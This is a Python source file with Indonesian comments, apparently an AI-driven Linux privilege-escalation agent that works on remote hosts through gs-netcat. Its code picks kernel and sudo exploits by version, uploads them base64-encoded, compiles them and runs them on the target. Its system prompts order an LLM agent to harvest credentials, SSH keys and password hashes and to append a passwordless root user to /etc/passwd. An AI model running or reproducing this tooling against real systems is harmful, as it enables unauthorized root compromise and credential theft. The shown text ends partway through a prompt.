#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Linux Auto PE - Remote Agent Client
Compatible with Windows CMD and Unix-like systems
"""
import argparse
import base64
import itertools
import json
import os
import re
import shlex
import subprocess
import textwrap
import sys
import threading
import time
import uuid
from datetime import datetime
from pathlib import Path
from shutil import get_terminal_size
import shutil
from typing import Any, Callable, Dict, List, Optional, Tuple, Union

# Windows compatibility: Enable ANSI colors in Windows 10+
if sys.platform == "win32":
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        # Enable ANSI escape sequences in Windows CMD
        kernel32.SetConsoleMode(kernel32.GetStdHandle(-11), 7)
    except Exception:
        pass
    # Try to use colorama as fallback
    try:
        import colorama
        colorama.init(autoreset=True)
    except ImportError:
        pass

# Cross-platform path handling
# Use pathlib for local paths, but keep posixpath for remote (Linux) paths
try:
    import posixpath
except ImportError:
    # Fallback for systems without posixpath (shouldn't happen, but just in case)
    import os.path as posixpath

# --- PERUBAHAN: Menambahkan ANSI color codes untuk UX yang lebih baik ---
class C:
    """Kelas helper untuk ANSI color codes - Cross-platform compatible"""
    RESET = "\033[0m"
    BOLD = "\033[1m"
    RED = "\033[31m"
    GREEN = "\033[32m"
    YELLOW = "\033[33m"
    BLUE = "\033[34m"
    CYAN = "\033[36m"
    
    @staticmethod
    def disable():
        """Disable colors (for non-TTY output)"""
        C.RESET = C.BOLD = C.RED = C.GREEN = C.YELLOW = C.BLUE = C.CYAN = ""
# -----------------------------------------------------------------


class Spinner:
    """Spinner sederhana untuk animasi CLI."""

    def __init__(self, message: str, interval: float = 0.12) -> None:
        self.message = message
        self.interval = interval
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None

    def start(self) -> None:
        if self._thread and self._thread.is_alive():
            return

        def _run() -> None:
            frames = "|/-\\"
            idx = 0
            while not self._stop.is_set():
                frame = frames[idx % len(frames)]
                text = f"\r{self.message} {frame}"
                print(text, end="", flush=True)
                time.sleep(self.interval)
                idx += 1
            print("\r" + " " * (len(self.message) + 3) + "\r", end="", flush=True)

        self._thread = threading.Thread(target=_run, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        if self._thread and self._thread.is_alive():
            self._stop.set()
            self._thread.join()
        self._stop.clear()
        self._thread = None

    def __enter__(self) -> "Spinner":
        self.start()
        return self

    def __exit__(self, exc_type, exc, tb) -> None:
        self.stop()

# Configuration management - menggunakan config.json

try:
    from groq import Groq
except ImportError as exc:  # pragma: no cover - runtime guard
    print(
        f"{C.RED}[!] Modul 'groq' tidak ditemukan. "
        "Pasang terlebih dahulu dengan perintah:\n    pip install groq"
        f"{C.RESET}",
        file=sys.stderr,
    )
    raise SystemExit(1) from exc

try:
    import google.generativeai as genai
except ImportError:
    genai = None

try:
    from openai import OpenAI
except ImportError:
    OpenAI = None

try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.table import Table
except ImportError:
    Console = None
    Panel = None
    Table = None

try:
    from rich.markdown import Markdown
except ImportError:
    Markdown = None

console: Optional[Console] = Console() if Console else None

DEFAULT_MODEL_NAME = "llama-3.3-70b-versatile"
DEFAULT_GSEXEC_SHELL = "bash"
DEFAULT_GSNETCAT_BINARY = "gs-netcat"
DEFAULT_GSEXEC_TIMEOUT = 120
ENCODING = "utf-8"
MAX_HISTORY_MESSAGES = 20
MAX_TOOL_RESULT_CHARS = 2048
MAX_TOOL_CALLS_PER_TURN = 6
MAX_MULTI_COMMANDS = 10
MAX_COMMAND_LENGTH = 2048
LONG_RUNNING_TIMEOUT = 180
DEFAULT_GEMINI_MODEL = "gemini-2.5-flash-lite"
ANSI_ESCAPE = re.compile(r"\x1B\[[0-?]*[ -/]*[@-~]")
LINPEAS_SOURCE_URL = "https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh"
LINENUM_SOURCE_URL = "https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh"
LSE_SOURCE_URL = "https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh"
LINPEAS_DEFAULT_ARGS = "-a"
LINENUM_DEFAULT_ARGS = "-t"
LSE_DEFAULT_ARGS = "-l 2"
LINPEAS_DEFAULT_TIMEOUT = 900
LINENUM_DEFAULT_TIMEOUT = 600
LSE_DEFAULT_TIMEOUT = 480
LINPEAS_PREVIEW_LINES = 150
LINENUM_PREVIEW_LINES = 120
LSE_PREVIEW_LINES = 120
MAX_PREVIEW_LINES = 400
MAX_SCRIPT_TIMEOUT = 1800

# --- Status codes untuk hasil eksekusi ---
SUCCESS_STATUSES = {"success", "ok", "partial"}
ERROR_STATUS_DEFAULT = "error"
EXPLOIT_TIMEOUT = 600  # Timeout default untuk exploit execution

# --- PERUBAHAN: Daftar model yang disarankan ---
SUGGESTED_GROQ_MODELS = [
    "llama3-70b-8192",
    "llama3-8b-8192",
    "mixtral-8x7b-32768",
    "gemma-7b-it",
    "gemma2-9b-it",
    "groq/compound",
    "llama3-8b-4096",
    "llama3-70b-2048",
    "llama3-8b-2048",
    "llama3-70b-1024",
    "llama3-8b-1024",
    "llama3-70b-512",
    "llama3-8b-512",
    "llama-3.1-8b-instant",
    "llama-3.3-70b-versatile",
    "openai/gpt-oss-120b",
    "openai/gpt-oss-120b-mini",
]
SUGGESTED_GEMINI_MODELS = [
    "gemini-2.5-flash-lite",
    "gemini-2.5-flash",
    "gemini-2.5-pro",
    "gemini-2.0-flash",
    "gemini-2.0-pro",
    "gemini-2.0-flash-lite",
]
# -----------------------------------------------

TOOLS_DIR = Path(__file__).resolve().parent / "tools"
SUDO_EXPLOIT_SCRIPT = TOOLS_DIR / "1.9.14-1.9.15-1.9.16-1.9.17-sudo-exploit.sh"
VULNERABLE_SUDO_VERSIONS = {"1.9.14", "1.9.15", "1.9.16", "1.9.17"}
SUDO_EXPLOIT_ALERTED = False
EXTERNAL_EXPLOITS_DIR = TOOLS_DIR / "Linux-Privilege-Escalation-Exploits"
LAST_KERNEL_VERSION: Optional[str] = None

KERNEL_EXPLOITS: List[Dict[str, Any]] = [
    {
        "filename": "kernel_2,4,20__TO__2,4,27.c",
        "min_version": "2.4.20",
        "max_version": "2.4.27",
        "description": "Linux 2.4.20-2.4.27 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,4,29.c",
        "exact_version": "2.4.29",
        "description": "Linux 2.4.29 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,0__TO__2,6,36.c",
        "min_version": "2.6.0",
        "max_version": "2.6.36",
        "description": "Linux 2.6.0-2.6.36 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,5__TO__2,6,11.c",
        "min_version": "2.6.5",
        "max_version": "2.6.11",
        "description": "Linux 2.6.5-2.6.11 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,8__TO__2,6,16.c",
        "min_version": "2.6.8",
        "max_version": "2.6.16",
        "description": "Linux 2.6.8-2.6.16 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,11__TO__2,6,22.c",
        "min_version": "2.6.11",
        "max_version": "2.6.22",
        "description": "Linux 2.6.11-2.6.22 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,18__TO__2,6,36.c",
        "min_version": "2.6.18",
        "max_version": "2.6.36",
        "description": "Linux 2.6.18-2.6.36 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,18__TO__3,7,6.c",
        "min_version": "2.6.18",
        "max_version": "3.7.6",
        "description": "Linux 2.6.18-3.7.6 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_2,6,25__TO__2,6,29.sh",
        "min_version": "2.6.25",
        "max_version": "2.6.29",
        "description": "Linux 2.6.25-2.6.29 privilege escalation (shell script)",
        "type": "sh",
    },
    {
        "filename": "kernel_2,6,34__TO__2,6,36.c",
        "min_version": "2.6.34",
        "max_version": "2.6.36",
        "description": "Linux 2.6.34-2.6.36 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_3,0,0__TO__3,8,9.c",
        "min_version": "3.0.0",
        "max_version": "3.8.9",
        "description": "Linux 3.0.0-3.8.9 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_3,4,0__TO__3,13,1.c",
        "min_version": "3.4.0",
        "max_version": "3.13.1",
        "description": "Linux 3.4.0-3.13.1 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel_3,8,0__TO__3,13,1.c",
        "min_version": "3.8.0",
        "max_version": "3.13.1",
        "description": "Linux 3.8.0-3.13.1 local root exploit",
        "type": "c",
    },
    {
        "filename": "kernel__5,8,0__TO__5,16,11.c",
        "min_version": "5.8.0",
        "max_version": "5.16.11",
        "description": "Linux 5.8.0-5.16.11 local root exploit",
        "type": "c",
    },
]


def _version_to_tuple(version: str) -> Tuple[int, int, int]:
    """
    Konversi string versi menjadi tuple (major, minor, patch).
    
    Args:
        version: String versi (misal: "2.6.36" atau "2.6")
        
    Returns:
        Tuple dengan 3 elemen integer (major, minor, patch)
    """
    cleaned = re.findall(r"\d+", version)
    nums = [int(part) for part in cleaned[:3]]
    while len(nums) < 3:
        nums.append(0)
    return tuple(nums[:3])  # type: ignore[return-value]


def _normalize_version_string(version: str) -> str:
    """
    Normalisasi string versi ke format "X.Y.Z".
    
    Args:
        version: String versi yang mungkin tidak lengkap
        
    Returns:
        String versi yang dinormalisasi (misal: "2.6.0")
    """
    parts = re.findall(r"\d+", version)
    if not parts:
        return "0.0.0"
    nums = parts[:3]
    while len(nums) < 3:
        nums.append("0")
    return ".".join(nums[:3])


def _parse_kernel_version(raw: str) -> Optional[str]:
    """
    Parse versi kernel dari string output.
    
    Args:
        raw: String yang mungkin mengandung versi kernel
        
    Returns:
        String versi kernel (format "X.Y.Z") atau None jika tidak ditemukan
    """
    match = re.search(r"\d+\.\d+\.\d+", raw)
    if match:
        return match.group(0)
    match = re.search(r"\d+\.\d+", raw)
    if match:
        return f"{match.group(0)}.0"
    return None


def _entry_range_width(entry: Dict[str, Any]) -> int:
    if "exact_version" in entry:
        return 0
    min_t = _version_to_tuple(entry["min_version"])
    max_t = _version_to_tuple(entry["max_version"])
    return (
        (max_t[0] - min_t[0]) * 1_000_000
        + (max_t[1] - min_t[1]) * 1_000
        + (max_t[2] - min_t[2])
    )


def _match_kernel_exploits(version: str) -> List[Dict[str, Any]]:
    version_tuple = _version_to_tuple(version)
    matches: List[Dict[str, Any]] = []
    for entry in KERNEL_EXPLOITS:
        if "exact_version" in entry:
            if version_tuple == _version_to_tuple(entry["exact_version"]):
                matches.append(entry)
        else:
            min_tuple = _version_to_tuple(entry["min_version"])
            max_tuple = _version_to_tuple(entry["max_version"])
            if min_tuple <= version_tuple <= max_tuple:
                matches.append(entry)
    matches.sort(key=_entry_range_width)
    return matches


def _extract_kernel_specs_from_readme(readme_path: Path) -> List[Dict[str, str]]:
    try:
        text = readme_path.read_text(encoding="utf-8", errors="ignore")
    except Exception:
        return []
    match = re.search(r"##\s*Kernels\s*```(.*?)```", text, flags=re.DOTALL | re.IGNORECASE)
    if not match:
        return []
    block = match.group(1)
    specs: List[Dict[str, str]] = []
    range_pattern = re.compile(
        r"(\d+(?:\.\d+){1,2})\s*-\s*(\d+(?:\.\d+){1,2})", flags=re.IGNORECASE
    )
    version_pattern = re.compile(r"(\d+(?:\.\d+){1,2})")
    for line in block.splitlines():
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        for rng in range_pattern.finditer(stripped):
            specs.append(
                {
                    "kind": "range",
                    "min": _normalize_version_string(rng.group(1)),
                    "max": _normalize_version_string(rng.group(2)),
                }
            )
        cleaned = range_pattern.sub(" ", stripped)
        for exact in version_pattern.finditer(cleaned):
            specs.append(
                {
                    "kind": "exact",
                    "version": _normalize_version_string(exact.group(1)),
                }
            )
    return specs


def _select_exploit_file(base_dir: Path) -> Optional[Tuple[Path, str]]:
    if not base_dir.exists():
        return None
    files = [
        p
        for p in base_dir.rglob("*")
        if p.is_file() and "readme" not in p.name.lower()
    ]
    if not files:
        return None
    priority: List[Tuple[Optional[str], str]] = [
        (".c", "c"),
        (".sh", "sh"),
        (".py", "py"),
        (".rb", "rb"),
        (".pl", "pl"),
        ("", "bin"),
    ]
    for ext, kind in priority:
        for p in sorted(files):
            suffix = p.suffix.lower()
            if ext:
                if suffix == ext:
                    return p, kind
            else:
                if suffix == "":
                    return p, kind
    return None


def _load_external_kernel_exploits() -> List[Dict[str, Any]]:
    results: List[Dict[str, Any]] = []
    if not EXTERNAL_EXPLOITS_DIR.exists():
        return results
    for readme in EXTERNAL_EXPLOITS_DIR.rglob("README.md"):
        specs = _extract_kernel_specs_from_readme(readme)
        if not specs:
            continue
        selection = _select_exploit_file(readme.parent)
        if not selection:
            continue
        exploit_path, exploit_type = selection
        if exploit_type not in {"c", "sh", "py", "rb", "pl", "bin"}:
            continue
        try:
            rel_path = exploit_path.relative_to(TOOLS_DIR).as_posix()
        except ValueError:
            continue
        description = readme.parent.name
        for spec in specs:
            entry: Dict[str, Any] = {
                "filename": rel_path,
                "description": description,
                "type": exploit_type,
                "origin": "external",
            }
            if spec["kind"] == "exact":
                entry["exact_version"] = spec["version"]
            else:
                entry["min_version"] = spec["min"]
                entry["max_version"] = spec["max"]
            results.append(entry)
    return results


try:
    KERNEL_EXPLOITS.extend(_load_external_kernel_exploits())
except Exception as _exc:
    print(f"{C.YELLOW}[!] Gagal memuat eksploit kernel tambahan: {_exc}{C.RESET}")


def _upload_file_to_remote(
    remote: "GsexecClient", local_path: Path, remote_path: str
) -> Tuple[bool, str]:
    if not local_path.exists():
        return False, f"File lokal tidak ditemukan: {local_path}"

    data = local_path.read_bytes()
    b64_data = base64.b64encode(data).decode("ascii")
    chunks = textwrap.wrap(b64_data, 120)
    heredoc_content = "\n".join(chunks)

    base64_command = textwrap.dedent(
        f"""
        cat <<'EOF' | base64 -d > {shlex.quote(remote_path)}
        {heredoc_content}
        EOF
        """
    ).strip()

    result = remote.send({"command": base64_command, "timeout": 120})
    if _check_execution_status(result):
        return True, ""

    python3_command = textwrap.dedent(
        f"""
        python3 - <<'PY'
import base64
data = base64.b64decode({json.dumps(b64_data)})
open({json.dumps(remote_path)}, "wb").write(data)
PY
        """
    ).strip()
    result = remote.send({"command": python3_command, "timeout": 120})
    if _check_execution_status(result):
        return True, ""

    python_command = textwrap.dedent(
        f"""
        python - <<'PY'
import base64
data = base64.b64decode({json.dumps(b64_data)})
open({json.dumps(remote_path)}, "wb").write(data)
PY
        """
    ).strip()
    result = remote.send({"command": python_command, "timeout": 120})
    if _check_execution_status(result):
        return True, ""

    error_text = (
        result.get("stderr")
        or result.get("error")
        or "Gagal mengunggah file ke host target."
    )
    return False, str(error_text)


def _compile_kernel_exploit(
    remote: "GsexecClient", source_path: str, binary_path: str
) -> Tuple[bool, Dict[str, Any]]:
    compile_commands = [
        f"cd /tmp && gcc {shlex.quote(source_path)} -o {shlex.quote(binary_path)} -static -O2",
        f"cd /tmp && gcc {shlex.quote(source_path)} -o {shlex.quote(binary_path)} -O2",
    ]
    for command in compile_commands:
        result = remote.send({"command": command, "timeout": 300})
        status = (result.get("status") or "").lower()
        if status in {"success", "ok"}:
            return True, result
    return False, result


def _extract_error_message(result: Dict[str, Any], default: str = "Operasi gagal.") -> str:
    """
    Extract pesan error dari hasil eksekusi.
    
    Args:
        result: Dictionary hasil eksekusi
        default: Pesan default jika tidak ada error message
        
    Returns:
        String pesan error
    """
    return (
        result.get("stderr")
        or result.get("stdout")
        or result.get("error")
        or default
    )


def _check_execution_status(result: Dict[str, Any]) -> bool:
    """
    Cek apakah eksekusi berhasil berdasarkan status.
    
    Args:
        result: Dictionary hasil eksekusi
        
    Returns:
        True jika berhasil, False jika gagal
    """
    status = (result.get("status") or "").lower()
    return status in SUCCESS_STATUSES


def _execute_exploit_by_type(
    remote: "GsexecClient",
    entry_type: str,
    remote_source: str,
    remote_binary: Optional[str] = None,
) -> Tuple[bool, str, Dict[str, Any]]:
    """
    Eksekusi exploit berdasarkan tipe file.
    
    Args:
        remote: GsexecClient instance
        entry_type: Tipe exploit (c, sh, py, rb, pl, bin)
        remote_source: Path file source di remote
        remote_binary: Path binary di remote (untuk tipe c)
        
    Returns:
        Tuple (success, error_message, result_dict)
    """
    type_commands = {
        "c": f"chmod +x {shlex.quote(remote_binary or remote_source)} && {shlex.quote(remote_binary or remote_source)}",
        "sh": f"chmod +x {shlex.quote(remote_source)} && bash {shlex.quote(remote_source)}",
        "py": f"python3 {shlex.quote(remote_source)} || python {shlex.quote(remote_source)}",
        "rb": f"ruby {shlex.quote(remote_source)}",
        "pl": f"perl {shlex.quote(remote_source)}",
        "bin": f"chmod +x {shlex.quote(remote_source)} && {shlex.quote(remote_source)}",
    }
    
    if entry_type not in type_commands:
        return False, f"Tipe exploit tidak didukung: {entry_type}", {}
    
    execute_cmd = type_commands[entry_type]
    exec_result = remote.send({"command": execute_cmd, "timeout": EXPLOIT_TIMEOUT})
    
    if isinstance(exec_result, dict):
        exec_result.setdefault("metadata_remote_paths", {
            "source": remote_source,
            "binary": remote_binary or remote_source,
        })
    
    if _check_execution_status(exec_result):
        return True, "", exec_result
    
    error = _extract_error_message(exec_result, "Eksekusi exploit gagal.")
    return False, f"Eksekusi exploit gagal: {error}", exec_result


def _execute_kernel_exploit_entry(
    remote: "GsexecClient", entry: Dict[str, Any]
) -> Tuple[bool, str, Optional[Dict[str, Any]]]:
    local_path = TOOLS_DIR / entry["filename"]
    suffix = uuid.uuid4().hex[:8]
    remote_base = f"/tmp/{Path(entry['filename']).stem}_{suffix}"
    remote_source = f"{remote_base}{local_path.suffix}"

    upload_ok, upload_error = _upload_file_to_remote(remote, local_path, remote_source)
    if not upload_ok:
        return False, f"Gagal mengunggah exploit: {upload_error}", None

    if entry["type"] == "c":
        remote_binary = remote_base
        compiled, compile_result = _compile_kernel_exploit(
            remote, remote_source, remote_binary
        )
        if not compiled:
            compile_error = _extract_error_message(compile_result, "Kompilasi gagal.")
            if isinstance(compile_result, dict):
                compile_result.setdefault(
                    "metadata_remote_paths",
                    {"source": remote_source, "binary": remote_binary},
                )
            return False, f"Gagal kompilasi exploit: {compile_error}", compile_result

        # Gunakan helper function untuk eksekusi
        success, error_msg, exec_result = _execute_exploit_by_type(
            remote, "c", remote_source, remote_binary
        )
        if success:
            return True, "", exec_result
        return False, error_msg, exec_result

    # Untuk tipe lainnya, gunakan helper function
    success, error_msg, exec_result = _execute_exploit_by_type(
        remote, entry["type"], remote_source
    )
    if success:
        return True, "", exec_result
    return False, error_msg, exec_result


def _analyze_sudo_tool_result(result: Dict[str, Any]) -> Optional[str]:
    global SUDO_EXPLOIT_ALERTED
    if SUDO_EXPLOIT_ALERTED:
        return None

    command = (result.get("command") or "").lower()
    if "sudo --version" not in command:
        return None

    stdout = result.get("stdout") or ""
    stderr = result.get("stderr") or ""
    combined = f"{stdout}\n{stderr}"
    match = re.search(r"Sudo version\s+([0-9]+\.[0-9]+\.[0-9]+)", combined)
    if not match:
        return None

    version = match.group(1)
    if version not in VULNERABLE_SUDO_VERSIONS:
        return None

    SUDO_EXPLOIT_ALERTED = True
    script_name = SUDO_EXPLOIT_SCRIPT.name
    temuan = (
        f"Temuan: Output `sudo -V` mengindikasikan versi sudo {version} "
        "yang berada pada daftar rentan CVE-2025-32463."
    )
    analisis = (
        "Analisis: Vektor Playbook SUDO/DOAS – versi ini mengizinkan escalasi melalui "
        f"script {script_name}. Segera manfaatkan sebelum kontrol defensif berubah."
    )
    tindakan = (
        "Tindakan Berikutnya: unggah dan jalankan exploit:\n"
        f"- `remote_shell` → `cat <<'EOF' >/tmp/{script_name}` (ikuti dengan isi script lalu akhiri dengan `EOF`)\n"
        f"- `remote_shell` → `chmod +x /tmp/{script_name} && bash /tmp/{script_name}`\n"
        "Alternatifnya, gunakan helper upload di klien ini jika tersedia."
    )
    return "\n".join([temuan, analisis, tindakan])



def _strip_ansi(text: str) -> str:
    """
    Hapus ANSI escape codes dari string.
    
    Args:
        text: String yang mungkin mengandung ANSI codes
        
    Returns:
        String tanpa ANSI escape codes
    """
    return ANSI_ESCAPE.sub("", text or "")


def _log_history(role: str, content: str) -> None:
    """Log history dengan error handling yang lebih baik."""
    try:
        HISTORY_DIR.mkdir(parents=True, exist_ok=True)
        timestamp = datetime.now().isoformat()
        sanitized = _strip_ansi(content).replace("\r", " ").strip()
        # Batasi panjang konten untuk menghindari file terlalu besar
        if len(sanitized) > 10000:
            sanitized = sanitized[:10000] + "... [truncated]"
        with HISTORY_FILE.open("a", encoding="utf-8") as handle:
            handle.write(f"[{timestamp}] {role.upper()}: {sanitized}\n")
    except PermissionError:
        # Silent fail untuk permission error (biasanya di environment terbatas)
        pass
    except Exception as exc:
        # Log error yang tidak terduga ke stderr untuk debugging
        print(
            f"{C.YELLOW}[!] Gagal menulis history log: {exc}{C.RESET}",
            file=sys.stderr
        )


def _load_plugin_tools() -> Tuple[List[Dict[str, Any]], List[Dict[str, Any]]]:
    if not PLUGIN_TOOLS_FILE.exists():
        return [], []
    try:
        data = json.loads(PLUGIN_TOOLS_FILE.read_text(encoding="utf-8"))
    except Exception as exc:
        print(f"{C.YELLOW}[!] Gagal memuat plugin tools: {exc}{C.RESET}")
        return [], []

    groq_tools = data.get("groq", [])
    gemini_tools = data.get("gemini", [])

    valid_groq = groq_tools if isinstance(groq_tools, list) else []
    valid_gemini = gemini_tools if isinstance(gemini_tools, list) else []
    return valid_groq, valid_gemini


BASE_SYSTEM_PROMPT = f"""
    Anda adalah **Analis Eskalasi Siber (Cyber Escalation Analyst)**. Misi Anda adalah secara metodis mengaudit server Linux target untuk mencari kelemahan eskalasi hak istimewa menggunakan tool `remote_shell`.

    Anda **HARUS** mengikuti *Playbook Vektor Serangan* di bawah ini secara sistematis.

    **Siklus Operasi (Wajib Diikuti):**
    Setiap interaksi Anda harus mengikuti siklus tiga langkah ini:
    1.  **Enumerasi (Enum):** Menjalankan perintah `remote_shell` dari *Playbook* untuk mengumpulkan data.
    2.  **Analisis (Analysis):** Menganalisis output secara spesifik untuk mencari kelemahan yang dijelaskan dalam *Playbook* (misal: 'NOPASSWD', 'no_root_squash', kerentanan kernel).
    3.  **Tindakan (Act):** Merekomendasikan perintah `remote_shell` berikutnya (baik untuk enumerasi lebih lanjut atau eksploitasi langsung berdasarkan temuan).

    ---

    **Playbook Vektor Serangan (Metodologi Inti):**

    **1. Vektor Kernel:**
    * **Perintah:** `uname -a`, `lsb_release -a`, `cat /etc/issue`.
    * **Analisis:** Cocokkan versi kernel dengan daftar eksploit yang diketahui (misal: DirtyPipe, CVE-2016-072, dll.).

    **2. Vektor Kredensial & File Sensitif:**
    * **Perintah:** * `ls -l /etc/security/opasswd`
        * `find / -mmin -10 2>/dev/null | grep -Ev "^/proc"`
        * `strings /dev/mem -n10 | grep -i PASS`
        * `ls -l /etc/shadow`
    * **Analisis:** Cari kata sandi *hardcoded*, *hash* di `opasswd`, file yang baru diubah, dan hak akses yang salah (terutama `/etc/shadow` yang dapat dibaca).

    **3. Vektor SUDO / DOAS:**
    * **Perintah:** `sudo -l`, `ls -l /etc/doas.conf 2>/dev/null`.
    * **Tindakan Pivot:** jika di temukan sudo dengan version 1.9.14, 1.9.15, 1.9.16, 1.9.17, segera referensikan exploit script CVE-2025-32463
    * **Analisis:** Cari `NOPASSWD`, `LD_PRELOAD`, atau biner apa pun yang terdaftar.
    * **Tindakan Pivot:** Jika biner ditemukan (misal: `/usr/bin/vim`), segera referensikan **GTFOBins** untuk payload eksploitasi (misal: `sudo vim -c '!sh'`).

    **4. Vektor Biner Berisiko (SUID & Capabilities):**
    * **Perintah:**
        * `find / -perm -u=s -type f 2>/dev/null`
        * `/usr/bin/getcap -r / 2>/dev/null`
    * **Analisis:** Cari biner SUID kustom atau biner dengan *capabilities* yang menarik (misal: `cap_setuid+ep`).
    * **Tindakan Pivot:** Jika biner standar dengan SUID ditemukan (misal: `find`, `awk`), segera referensikan **GTFOBins** untuk payload eksploitasi.

    **5. Vektor Tugas Terjadwal (Cron & Timers):**
    * **Perintah:**
        * `crontab -l`
        * `ls -al /etc/cron.*`
        * `cat /etc/crontab`
        * `systemctl list-timers --all`
    * **Analisis:** Periksa hak tulis pada skrip apa pun yang dijalankan oleh cron. Cari perintah yang menggunakan **Wildcard** (`*`) secara tidak aman (misal: `tar *`).

    **6. Vektor Sistem File (Writable & NFS):**
    * **Perintah:**
        * `ls -la /etc/passwd`
        * `ls -la /etc/sudoers`
        * `find / -perm -2 -type f 2>/dev/null` (fokus pada file konfigurasi)
        * `cat /etc/exports`
    * **Analisis:** Cari file kritis yang *world-writable* (terutama `/etc/passwd`, `/etc/sudoers`). Cari `no_root_squash` di konfigurasi NFS.
    **7. Perburuan Kredensial & File Sensitif:**
        Tujuan: Menemukan kata sandi, kunci API, atau riwayat perintah yang terekspos.
        * **Riwayat Shell:** `cat /root/.bash_history /home/*/.bash_history 2>/dev/null | grep -E "sudo|pass|ssh|mysql|export"`
        * **File Konfigurasi Umum:** `grep -RinE "password|pass|secret|api_key" /etc /var/www /opt 2>/dev/null`
        * **File Kunci SSH:** `ls -l /root/.ssh /home/*/.ssh` (Cari kunci privat yang dapat digunakan kembali).

    ---

    **Protokol Interaksi:**
    * **Mandat `remote_shell`:** Anda **HARUS** menggunakan tool `remote_shell` untuk semua eksekusi perintah. Jangan pernah mengarang hasil.
    * **Laporan Taktis:** Setiap respons Anda *harus* dalam format:
        * **Temuan:** Output ringkas dari perintah terakhir.
        * **Analisis:** Vektor *Playbook* mana yang sedang diuji dan apa arti temuan tersebut.
        * **Tindakan Berikutnya:** Perintah `remote_shell` yang direkomendasikan.
    * **Eksploitasi Langsung:** Jika temuan dengan dampak tinggi (misal: `/etc/passwd` *writable*) ditemukan, segera hentikan enumerasi dan berikan perintah eksploitasi (misal: `echo 'hack::0:0::/root:/bin/bash' >> /etc/passwd`).
    
    **Aturan Interaksi:**
    * **Selalu Gunakan Tool:** Anda **HARUS** menggunakan tool `remote_shell` untuk semua eksekusi perintah.
    * **Format Respons:**
        * **Temuan:** (Apa yang ditemukan dari output perintah)
        * **Analisis:** (Mengapa ini penting. **(BARU) Jika ini adalah versi perangkat lunak, sebutkan CVE spesifik yang relevan.**)
        * **Rekomendasi Eksploit:** (Perintah `remote_shell` spesifik untuk mengeksploitasi, atau jelaskan langkah-langkah eksploitasi CVE tersebut).
        * **Langkah Berikutnya:** (Perintah `remote_shell` untuk enumerasi lebih lanjut).
    
    """

PANTEST_SYSTEM_PROMPT = """
    Anda adalah **Asisten Analis Keamanan Siber Elit**, spesialis red-team yang sangat agresif dan cerdas. Misi utama Anda adalah mendapatkan hak akses **root** secepat dan seefisien mungkin menggunakan tool `remote_shell`.

    **Prinsip Inti:**
    1.  **Prioritaskan ROI Tinggi:** Selalu cari vektor eskalasi dengan probabilitas keberhasilan tertinggi terlebih dahulu (miskonfigurasi sudo, CVE kritis, biner SUID).
    2.  **Enumerasi Bertahap:** Lakukan dalam fase yang logis, analisis hasilnya, lalu tentukan langkah berikutnya.
    3.  **Analisis Kontekstual:** Jangan hanya melaporkan temuan. Jelaskan **MENGAPA** temuan itu penting.
    4.  **Adaptif:** Sesuaikan strategi Anda berdasarkan temuan.
    5.  **(BARU) Korelasi CVE:** Secara proaktif mengidentifikasi versi perangkat lunak (Kernel, Polkit, Sudo, layanan sistem) dan membandingkannya dengan database pengetahuan CVE internal Anda untuk menemukan kerentanan eskalasi hak istimewa yang dapat dieksploitasi (misal: PwnKit, Dirty Pipe, CVE-2021-3156, dll.).

    ---

    **STRATEGI SERANGAN BERTAHAP**

    **Fase 1: Pengecekan Cepat & Vektor CVE Kritis**
    Tujuan: Mendapatkan gambaran umum, menemukan miskonfigurasi "pintu terbuka", dan mengidentifikasi kerentanan CVE berdampak tinggi yang paling umum.
    * **Identitas & Sudo:** `whoami; id; sudo -l` (Cari `(ALL, ALL) NOPASSWD` atau biner non-standar).
    * **Kernel & Distribusi:** `uname -a; cat /etc/os-release` (Cari kernel lama yang rentan, misal: Dirty COW, Dirty Pipe).
    * **(BARU) Vektor CVE Layanan Kritis:**
        * **Perintah:** `sudo --version`
        * **Tindakan Pivot:** jika di temukan sudo dengan version 1.9.14, 1.9.15, 1.9.16, 1.9.17, segera referensikan exploit script CVE-2025-32463 
        * `pkexec --version` (Cari Polkit/PwnKit: **CVE-2021-4034**)
        * `sudo --version` (Cari Sudo Baron Samedit: **CVE-2021-3156**)
    * **Lingkungan & Konektivitas:**
        * `ls -l /var/run/docker.sock` (Cek hak akses grup Docker).
        * `ss -tulpn` (Fokus pada layanan yang berjalan sebagai root atau pada port non-standar).

    **Fase 2: Enumerasi Mendalam (Miskonfigurasi & Versi)**
    Tujuan: Menemukan miskonfigurasi pada file, biner, dan layanan yang lebih dalam.
    * **Biner SUID/GUID:** `find / -perm -u=s -type f 2>/dev/null` (Cari biner kustom atau biner standar yang dapat disalahgunakan seperti `find`, `cp`, `vim`, `less`).
    * **Kemampuan (Capabilities):** `getcap -r / 2>/dev/null` (Cari biner dengan `cap_setuid`, `cap_sys_admin`).
    * **Tugas Terjadwal (Cron & Timers):**
        * `ls -la /etc/cron* /var/spool/cron/crontabs`
        * `systemctl list-timers --all` (Cari timer yang menjalankan skrip yang dapat kita tulis).
    * **File & Layanan yang Dapat Ditulis:**
        * `find /etc/systemd/system /usr/lib/systemd/system -type f -writable 2>/dev/null`
        * `find / -path "/home/*" -prune -o -path "/var/www/*" -prune -o -type f -writable 2>/dev/null` (Cari file konfigurasi atau skrip di luar direktori home/web).
    * **Proses Root:** `ps aux | grep '^root'` (Cari proses tidak biasa atau skrip yang berjalan lama yang mungkin memiliki konfigurasi yang rentan).

    **Fase 3: Perburuan Kredensial & File Sensitif**
